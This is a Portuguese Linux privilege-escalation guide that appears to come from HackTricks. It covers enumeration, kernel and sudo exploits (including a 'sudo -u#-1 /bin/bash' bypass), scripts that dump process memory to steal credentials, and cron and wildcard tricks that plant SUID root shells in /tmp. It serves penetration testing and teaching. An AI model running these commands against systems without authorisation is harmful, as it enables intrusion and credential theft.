# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Escalonamento de privilégios no Linux

{{#include ../../../banners/hacktricks-training.md}}

Para obter um contexto mais amplo e conhecer fluxos históricos de enumeração, consulte os recursos g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation e linux-private-i listados nas referências.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Informações do sistema

### <span class="translation-source-anchor" id="os-info"></span>Informações do sistema operacional

Vamos começar obtendo algumas informações sobre o sistema operacional em execução

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Caminho

Se você **tiver permissão de gravação em qualquer pasta dentro da variável `PATH`** , poderá conseguir sequestrar algumas bibliotecas ou binários:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Informações do ambiente

Há informações interessantes, senhas ou chaves de API nas variáveis de ambiente?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Exploits do kernel

Verifique a versão do kernel e se existe algum exploit que possa ser usado para escalar privilégios

A [seção Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) reúne casos de escalonamento local e links para análises mais aprofundadas do kernel Linux em Binary Exploitation. Verifique a compilação e a configuração afetadas antes de testar um caso de estudo.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Você pode encontrar aqui uma boa lista de kernels vulneráveis e alguns exploits já **compilados** : [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) e [exploits do Exploit-DB](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Outros sites onde você pode encontrar alguns **exploits compilados**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Para extrair da página todas as versões vulneráveis do kernel, você pode fazer o seguinte:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Ferramentas que podem ajudar a procurar exploits do kernel:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (execute na vítima; verifica exploits apenas para o kernel 2.x)

Sempre **pesquise a versão do kernel no Google**; talvez ela esteja mencionada em algum exploit do kernel e, assim, você terá certeza de que esse exploit é válido.

Técnicas adicionais de exploração do kernel:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Escalonamento de privilégios no Linux — kernel Linux <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Versão do Sudo

Com base nas versões vulneráveis do sudo indicadas em:

```bash
searchsploit sudo
```

Você pode verificar se a versão do sudo está vulnerável usando este grep.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

O sudo upstream **da versão 1.9.14 até a 1.9.17** permite que usuários locais sem privilégios elevem seus privilégios a root por meio da opção `--chroot` quando o sudo carrega `/etc/nsswitch.conf` de um diretório controlado pelo usuário; o upstream corrigiu isso na versão **1.9.17p1**. Verifique todos os binários sudo executáveis com setuid de root nos caminhos relevantes, pois `sudo -V` informa apenas o binário selecionado por `PATH`. Os pacotes das distribuições podem incluir a correção retroativamente sem alterar a string da versão upstream; portanto, verifique também o status do pacote do fornecedor. Consulte o [aviso do mantenedor do sudo](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Aqui está um [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) para explorar essa [vulnerabilidade](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Antes de executar o exploit, verifique se a sua versão do `sudo` está vulnerável e se oferece suporte ao recurso `chroot`.  

Para mais informações, consulte o [aviso original sobre a vulnerabilidade](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Contorno das regras do sudo baseadas em host (CVE-2025-32462)

O sudo upstream **da versão 1.8.8 até a 1.9.17** pode avaliar regras do sudoers baseadas em host usando o **nome de host fornecido pelo usuário** de `sudo -h <host>` em vez do **nome de host real**; o upstream corrigiu isso na versão **1.9.17p1**. O usuário ainda precisa ter uma entrada correspondente no sudoers do host selecionado. Revise os backports do fornecedor e os binários alternativos do sudo, além da política local. Consulte o [aviso do mantenedor do sudo](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Versão vulnerável do sudo
- Regras do sudoers específicas do host (o host não é nem o nome de host atual nem `ALL`)

Exemplo de padrão do sudoers:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Explore falsificando o host permitido:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Se a resolução do nome selecionado ficar bloqueada, verifique como esse nome é resolvido no host. O simples fato de ver um nome em um log ou arquivo de configuração não significa que ele possa ser resolvido, e alterar `/etc/hosts` normalmente exige acesso de escrita privilegiado.

#### sudo < v1.8.28

Este [contorno upstream do UID de Runas](https://ubuntu.com/security/CVE-2019-14287) exige uma regra efetiva do sudo que permita executar um comando como qualquer usuário, exceto root, como `ALL` users, while excluding root, such as `(ALL, !root) /bin/bash`. O usuário que invoca o comando também precisa ter permissão para usar essa regra, incluindo qualquer requisito de autenticação. Consulte o aviso do pacote instalado: os fornecedores incluíram a correção retroativamente em versões cujo número upstream exibido ainda é inferior a 1.8.28. Uma regra `!root` ou uma versão antiga, por si só, não confirma a exposição. Não teste um comando privilegiado durante a enumeração passiva.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Falha na verificação da assinatura do Dmesg

Confira a **caixa smasher2 do HTB** para ver um **exemplo** de como essa vulnerabilidade poderia ser explorada

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Mais enumeração do sistema

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Enumere as possíveis defesas

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SElinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Escapada de contêiner

Se você estiver dentro de um contêiner, comece pela seção a seguir sobre segurança de contêineres e depois avance para as páginas de exploração específicas do ambiente de execução:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Unidades

Confira **o que está montado e desmontado**, onde e por quê. Se algo estiver desmontado, você pode tentar montá-lo e procurar informações privadas

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Software útil

Enumere os binários úteis

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Além disso, confira se **há algum compilador instalado**. Isso é útil caso você precise usar algum exploit de kernel, pois é recomendável compilá-lo na máquina em que você pretende usá-lo (ou em uma semelhante)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Software vulnerável instalado

Confira a **versão dos pacotes e serviços instalados**. Talvez haja alguma versão antiga do Nagios, por exemplo, que possa ser explorada para escalar privilégios…\
É recomendável verificar manualmente a versão dos softwares instalados mais suspeitos.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Se você tiver acesso SSH à máquina, também poderá usar o **openVAS** para verificar se há softwares desatualizados e vulneráveis instalados na máquina.

> [!NOTE] > _Observe que esses comandos exibem muitas informações que, em sua maioria, serão inúteis. Portanto, é recomendável usar aplicativos como o OpenVAS ou similares, que verificam se alguma versão de software instalada está vulnerável a exploits conhecidos_

## <span class="translation-source-anchor" id="processes"></span>Processos

Dê uma olhada em **quais processos** estão sendo executados e confira se algum processo tem **mais privilégios do que deveria** (talvez um Tomcat sendo executado pelo root?)

```bash
ps aux
ps -ef
top -n 1
```

Sempre verifique se há [**depuradores de electron/cef/chromium** em execução; você pode explorá-los para escalar privilégios](../../software-information/electron-cef-chromium-debugger-abuse.md). O **Linpeas** os detecta verificando o parâmetro `--inspect` na linha de comando do processo.\
Verifique também **se você tem privilégios sobre os binários dos processos**; talvez possa sobrescrever algum.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Cadeias de processos pai-filho entre usuários

Um processo filho executado com um **usuário diferente** do processo pai não é automaticamente malicioso, mas é um **sinal útil para triagem**. Algumas transições são esperadas (`root` iniciando um usuário de serviço, gerenciadores de login criando processos de sessão), mas cadeias incomuns podem revelar wrappers, auxiliares de depuração, persistência ou limites fracos de confiança em tempo de execução.

Revisão rápida:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Se encontrar uma cadeia inesperada, inspecione a linha de comando do processo pai e todos os arquivos que influenciam seu comportamento (`config`, `EnvironmentFile`, scripts auxiliares, diretório de trabalho, argumentos graváveis). Em vários casos reais de escalonamento de privilégios, não era possível gravar no próprio processo filho, mas a **configuração controlada pelo processo pai** ou a cadeia de auxiliares era vulnerável.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Executáveis excluídos e arquivos excluídos ainda abertos

Artefatos de tempo de execução muitas vezes continuam acessíveis **após a exclusão**. Isso é útil tanto para escalonamento de privilégios quanto para recuperar evidências de um processo que já tem arquivos confidenciais abertos.

Verifique se há executáveis excluídos:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Se `/proc/<PID>/exe` apontar para `(deleted)`, o processo ainda está executando a imagem antiga do binário a partir da memória. Esse é um forte sinal para investigar, porque:

- o executável removido pode conter strings interessantes ou credenciais
- o processo em execução ainda pode expor descritores de arquivo úteis
- um binário privilegiado excluído pode indicar adulteração recente ou uma tentativa de limpeza

Colete globalmente os arquivos excluídos que ainda estão abertos:

```bash
lsof +L1
```

Se encontrar um descritor interessante, recupere-o diretamente:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Isso é especialmente valioso quando um processo ainda mantém aberto um segredo, script, exportação de banco de dados ou arquivo de sinalização excluído.

### <span class="translation-source-anchor" id="process-monitoring"></span>Monitoramento de processos

Você pode usar ferramentas como [**pspy**](https://github.com/DominicBreuker/pspy) para monitorar processos. Isso pode ser muito útil para identificar processos vulneráveis que são executados com frequência ou quando um conjunto de requisitos é atendido.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>ProcMon do Linux via sudo

O [ProcMon para Linux](https://github.com/microsoft/ProcMon-for-Linux) pode rastrear processos selecionados e chamadas de sistema e salvar um rastreamento SQLite. Se `sudo -l` permitir a execução irrestrita de um comando `procmon` com capacidade de root, avalie se ele poderia observar a entrada ou saída do processo de outro usuário. Essa permissão é apenas uma pista para revisão: o suporte do tracer, a política efetiva e a atividade de um processo adequado são fatores importantes. Os arquivos de rastreamento podem conter segredos; por isso, inspecione cuidadosamente as exportações autorizadas e evite coletar dados de processos não relacionados.

### <span class="translation-source-anchor" id="process-memory"></span>Memória do processo

Alguns serviços de um servidor armazenam **credenciais em texto simples na memória**.\
Normalmente, você precisará de **privilégios de root** para ler a memória de processos pertencentes a outros usuários; portanto, isso costuma ser mais útil quando você já é root e quer descobrir mais credenciais.\
No entanto, lembre-se de que **como usuário comum, você pode ler a memória dos processos que possui**.

> [!WARNING]
> Observe que hoje em dia a maioria das máquinas **não permite ptrace por padrão** , o que significa que você não pode despejar outros processos pertencentes ao seu usuário sem privilégios.
>
> O arquivo _**/proc/sys/kernel/yama/ptrace_scope**_ controla a acessibilidade do ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: todos os processos podem ser depurados, desde que tenham o mesmo uid. Essa é a forma clássica de funcionamento do ptrace.
> - **kernel.yama.ptrace_scope = 1**: somente um processo pai pode ser depurado.
> - **kernel.yama.ptrace_scope = 2**: somente o administrador pode usar ptrace, pois isso requer o recurso CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: nenhum processo pode ser rastreado com ptrace. Depois de definido, é necessário reiniciar o sistema para habilitar o ptrace novamente.

Um processo com o mesmo UID que desbloqueia brevemente um cofre de senhas pode constituir um limite de credenciais separado. Quando o rastreamento é permitido, um processo ativo e passível de despejo pode expor a senha do cofre por meio de suas chamadas de sistema de entrada ou da memória, embora o próprio arquivo criptografado do cofre permaneça protegido. `ptrace_scope=0` é apenas um dos pré-requisitos: credenciais correspondentes, a possibilidade de despejo do processo-alvo, outros módulos de segurança do Linux e o tempo de vida do processo também são relevantes. Para que uma entrada do cofre se torne um login de root no Unix, é necessário verificar separadamente a reutilização de credenciais. A enumeração de rotina deve informar a política e os caminhos candidatos de processos ou cofres, sem capturar entradas nem exibir segredos. Consulte a [documentação do Yama do kernel](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) e as [verificações de acesso do ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Se você tiver acesso à memória de um serviço FTP, por exemplo, poderá obter o heap e pesquisar as credenciais nele.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>Script do GDB

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps e /proc/$pid/mem

Para um determinado ID de processo, **maps mostra como a memória está mapeada no espaço de endereçamento virtual desse processo** ; também mostra as **permissões de cada região mapeada**. O pseudoarquivo **mem** **expõe a própria memória do processo**. A partir do arquivo **maps** , sabemos quais **regiões da memória podem ser lidas** e seus deslocamentos. Usamos essas informações para **posicionar-nos no arquivo mem e despejar todas as regiões legíveis** em um arquivo.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` fornece acesso à memória **física** do sistema, não à memória virtual. O espaço de endereçamento virtual do kernel pode ser acessado usando /dev/kmem.\
Normalmente, `/dev/mem` só pode ser lido por **root** e pelo grupo **kmem** .

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump para Linux

O ProcDump é uma recriação para Linux da clássica ferramenta ProcDump do conjunto de ferramentas Sysinternals para Windows. Obtenha-o em [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Ferramentas

Para despejar a memória de um processo, você pode usar:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Você pode remover manualmente os requisitos de root e despejar o processo pertencente a você
- Script A.5 de [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (é necessário ser root)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Credenciais da memória do processo

#### <span class="translation-source-anchor" id="manual-example"></span>Exemplo manual

Se você descobrir que o processo de autenticação está em execução:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Você pode despejar o processo (consulte as seções anteriores para encontrar diferentes maneiras de despejar a memória de um processo) e procurar credenciais na memória:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

A ferramenta [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) vai **roubar credenciais em texto simples da memória** e de alguns **arquivos conhecidos**. Ela precisa de privilégios de root para funcionar corretamente.

| Recurso                                           | Nome do processo         |
| ------------------------------------------------- | -------------------- |
| Senha do GDM (Kali Desktop, Debian Desktop)       | gdm-password         |
| Chaveiro do Gnome (Ubuntu Desktop, ArchLinux Desktop) | daemon do chaveiro do GNOME |
| LightDM (Ubuntu para desktop)                          | lightdm              |
| VSFTPd (conexões FTP ativas)                   | vsftpd               |
| Apache2 (sessões HTTP Basic Auth ativas)         | apache2              |
| OpenSSH (sessões SSH ativas - uso do sudo)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Expressões regulares de pesquisa/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Tarefas agendadas/Cron

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Interface do Crontab UI (alseambusher) em execução como root – escalação de privilégios por meio do agendador baseado na Web

Se um painel Web “Crontab UI” (alseambusher/crontab-ui) estiver em execução como root e vinculado apenas ao loopback, ainda será possível acessá-lo por meio do encaminhamento de porta local SSH e criar uma tarefa privilegiada para escalar privilégios.<sup>[[1]](#references)[[4]](#references)</sup>

Fluxo típico
- Descubra a porta disponível apenas no loopback (por exemplo, 127.0.0.1:8000) e o realm de autenticação Basic via `ss -ntlp` / `curl -v localhost:8000`
- Encontre credenciais em artefatos operacionais:
  - Backups/scripts com `zip -P <password>`
  - unidade systemd que expõe `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Crie o túnel e faça login:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Crie uma tarefa com privilégios elevados e execute-a imediatamente (cria um shell SUID):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Use-o:
```bash
/tmp/rootshell -p   # root shell
```

Reforço da segurança
- Não execute o Crontab UI como root; restrinja-o a um usuário dedicado com permissões mínimas
- Vincule-o ao localhost e restrinja também o acesso por firewall/VPN; não reutilize senhas
- Evite inserir segredos em arquivos de unidade; use cofres de segredos ou um EnvironmentFile acessível somente pelo root
- Ative auditoria/registro em log para execuções de tarefas sob demanda

Verifique se alguma tarefa agendada está vulnerável. Talvez você possa tirar proveito de um script executado pelo root (vulnerabilidade de curinga? É possível modificar arquivos usados pelo root? Usar links simbólicos? Criar arquivos específicos no diretório usado pelo root?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Se `run-parts` for usado, verifique quais nomes serão realmente executados:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Isso evita falsos positivos. Um diretório periódico com permissão de escrita só é útil se o nome do arquivo do seu payload corresponder às regras locais de `run-parts`.

### <span class="translation-source-anchor" id="cron-path"></span>Caminho do Cron

Por exemplo, dentro de _/etc/crontab_ você pode encontrar o PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Observe que o usuário "user" tem permissões de escrita em /home/user_)

Se, dentro desse crontab, o usuário root tentar executar algum comando ou script sem definir o caminho. Por exemplo: _\* \* \* \* root overwrite.sh_\
Então, você pode obter um shell root usando:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron usando um script com curinga (injeção de curinga)

Se um script executado pelo root tiver um “**\***” dentro de um comando, você poderá explorar isso para provocar situações inesperadas (como escalonamento de privilégios). Exemplo:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Se o curinga for precedido por um caminho como** _**/some/path/\***_ **, ele não é vulnerável (nem mesmo** _**./\***_ **é).**

Leia a página a seguir para conhecer mais truques de exploração de curingas:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Injeção por expansão aritmética do Bash em analisadores de logs do cron

A aritmética do Bash pode interpretar texto não confiável como uma expressão. Em contextos afetados do Bash, um índice de array dentro dessa expressão pode avaliar uma substituição de comando. Se um analisador/cron privilegiado inserir texto de log controlado por um invasor em uma comparação aritmética desse tipo, a substituição poderá ser executada com a identidade do analisador.<sup>[[22]](#references)</sup> Isso depende da expressão exata do Bash e da versão; uma string `$(...)0` isolada em uma variável expandida não é, por si só, uma demonstração confiável de reavaliação.

A entrada também pode vir de metadados de arquivos ou de outro campo lido de um local gravável pelo usuário. Por exemplo, um script de limpeza privilegiado que lê a tag `Producer` de uma imagem e a compara com `[[ "$producer" -eq "expected" ]]` realiza uma comparação aritmética, embora a variável esteja entre aspas. Rastreie a identidade usada na tarefa agendada, quais arquivos podem fornecer a tag, quaisquer transformações feitas antes da comparação e o comportamento exato do Bash. Para rótulos de texto, use uma comparação de strings; para números, valide a entrada para garantir que contenha apenas dígitos decimais antes de fazer cálculos aritméticos. Consulte as [regras de aritmética do Bash](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Padrão vulnerável típico:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Verificação segura do comportamento local do mecanismo de índice de array (sem processo privilegiado nem alteração de arquivos):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Rastreie o script agendado real e o caminho literal de entrada que ele abre. Mesmo quando o próprio arquivo de log não é gravável, um usuário que possa gravar no diretório pai e percorrê-lo, desde que ele não tenha o sticky bit, talvez consiga substituir a entrada do diretório; `namei -l` ajuda a distinguir essas permissões. Um caminho de log gravável diferente, um agendador ilegível ou um analisador que nunca avalia esse campo como aritmética do Bash não comprova essa possibilidade.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Substituição de script do cron e links simbólicos

Se você **pode modificar um script cron** executado pelo root, pode obter um shell com muita facilidade:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Se o script executado pelo root usa um **diretório ao qual você tem acesso total**, talvez seja útil excluir essa pasta e **criar um diretório de link simbólico para outro** que contenha um script controlado por você.

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Validação de links simbólicos e manipulação mais segura de arquivos

Ao analisar scripts/binários privilegiados que leem ou gravam arquivos por caminho, verifique como os links são tratados:

- `stat()` segue um link simbólico e retorna os metadados do destino.
- `lstat()` retorna os metadados do próprio link.
- `readlink -f` e `namei -l` ajudam a resolver o destino final e mostram as permissões de cada componente do caminho.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Para defensores/desenvolvedores, padrões mais seguros contra truques com links simbólicos incluem:

- `O_EXCL` com `O_CREAT`: falha se o caminho já existir (impede links/arquivos criados previamente por um invasor).
- `openat()`: opera em relação a um descritor de arquivo de diretório confiável.
- `mkstemp()`: cria arquivos temporários atomicamente com permissões seguras.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Binários cron assinados personalizados com payloads graváveis
Um usuário comum que pode gravar no binário exato executado por uma tarefa cron do root pode ultrapassar um limite de privilégios, mas uma verificação de assinatura personalizada pode rejeitar uma substituição não assinada. No caso documentado, o ELF pertencente ao root tinha o modo `0760`, permitindo que um membro do grupo o modificasse enquanto o proprietário root podia executá-lo. Um rastreamento de processos visível mostrou `objcopy` extraindo `.text_sig` antes de a tarefa executar o binário; o script verificador completo não estava legível.<sup>[[2]](#references)</sup>

A substituição que funcionou foi assinada com material de assinatura privado vazado, usando um assinador ELF. A [documentação do formato](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) descreve uma seção de assinatura derivada de `.text` do executável. Não foi demonstrado que simplesmente adicionar um certificado ou uma string correspondente a `.text_sig` satisfaça o verificador não visível. Verifique o caminho realmente agendado, o acesso efetivo de gravação, a invocação pelo root e a política do verificador antes de concluir que um binário assinado e gravável é explorável. Uma seção `.text_sig`, por si só, é apenas uma pista para análise.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Tarefas cron frequentes

Você pode monitorar os processos para procurar aqueles que são executados a cada 1, 2 ou 5 minutos. Talvez você possa tirar proveito disso e escalar privilégios.

Por exemplo, para **monitorar a cada 0,1 s durante 1 minuto**, **ordenar pelos comandos menos executados** e excluir os comandos que foram executados mais vezes, você pode fazer o seguinte:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Você também pode usar** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (ele monitorará e listará todos os processos iniciados).

